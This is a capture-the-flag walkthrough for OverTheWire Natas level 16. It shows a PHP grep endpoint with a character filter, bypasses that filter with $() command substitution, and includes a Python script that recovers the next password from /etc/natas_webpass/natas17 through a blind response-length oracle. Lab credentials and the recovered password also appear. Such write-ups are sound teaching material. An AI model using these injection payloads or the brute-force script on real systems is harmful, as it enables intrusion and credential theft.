---
title: "OverTheWire Natas — Level 15 → 16"
description: "A step by step tutorial for OverTheWire Natas Level 15 → 16."
pubDate: "2024-03-18"
slug: "overTheWire-Natas-Level-15-to-16"
category: "Web"
series: "natas"
seriesOrder: 16
difficulty: "Intermediate"
tags: ["overthewire", "web", "php", "command-injection", "regex-bypass", "automation"]
officialUrl: "https://overthewire.org/wargames/natas/natas16.html"
comments: true
readingTime: 2
---

## Login

URL: <http://natas16.natas.labs.overthewire.org>  
Credentials: **natas16:hPkjKYviLQctEW33QmuXL6eDVfMW4sGo**

```bash
# Using curl (optional):
curl -u natas16:hPkjKYviLQctEW33QmuXL6eDVfMW4sGo 
  http://natas16.natas.labs.overthewire.org/
````

![homepage](/assets/images/natas/level-15-to-16/homepage.jpg)

---

## Task

The page lets us search inside a dictionary with **grep**, but the input is filtered.
Characters like `; | & \` ' "`are blocked — yet`\$ ( )\` are still allowed.

That means we can use **command substitution**: `$( <command> )`.

---

## A little bit of Theory

From the source:

```php
if(preg_match('/[;|&`\'"]/', $key)) {
    print "Input contains an illegal character!";
} else {
    passthru("grep -i \"$key\" dictionary.txt");
}
```

* `passthru()` runs our input inside `grep`.
* By injecting `$(...)`, we can make grep’s pattern dynamic.
* Trick: use grep itself to test password prefixes from `/etc/natas_webpass/natas17`.

---

## Approach

We inject payloads like:

```
$(grep -E ^<prefix>.* /etc/natas_webpass/natas17)
```

* If `<prefix>` matches the start of the password → inner `grep` prints the password → outer `grep` finds **no matches** → page is short.
* If not → output is empty → outer `grep` searches the dictionary normally → page is long.

So by measuring **response length**, we can brute-force the password.

---

## Solution

### Step 1: Manual test

Try:

```
$(echo test)
```

You’ll see lots of dictionary matches containing “test”.

![probe](/assets/images/natas/level-15-to-16/probe.jpg)

### Step 2: Automate with Python

```python
import requests, sys
from string import ascii_lowercase, ascii_uppercase, digits

charset = ascii_lowercase + ascii_uppercase + digits
s = requests.Session()
s.auth = ('natas16', 'hPkjKYviLQctEW33QmuXL6eDVfMW4sGo')

password = ""
# adjust if your instance differs
TRUE_LEN = 1105

while len(password) < 32:
    for ch in charset:
        prefix = password + ch
        payload = {'needle': f'$(grep -E ^{prefix}.* /etc/natas_webpass/natas17)'}
        r = s.get('http://natas16.natas.labs.overthewire.org/index.php', params=payload)

        if len(r.text) == TRUE_LEN:
            sys.stdout.write(ch)
            sys.stdout.flush()
            password += ch
            break
```

![script-run](/assets/images/natas/level-15-to-16/run.jpg)

---

## Password

```
EqjHJbo7LFNb8vwhHb9s75hokh5TF0OC
```

---

**Troubleshooting**

* Getting only “illegal character”? → Make sure payload doesn’t contain blocked symbols.
* Wrong length? → Print `len(r.text)` for true/false cases and adjust `TRUE_LEN`.
* Script stuck? → Double-check `charset` and the path `/etc/natas_webpass/natas17`.

---

**Congrats 🎉** You’ve used a blind **command injection** oracle to recover the password for **natas17**!

---

## Thanks for reading!

Until next time — **Otsumachi!!** 💖☄️✨

![Cinema](/assets/images/advice/cinema.gif)
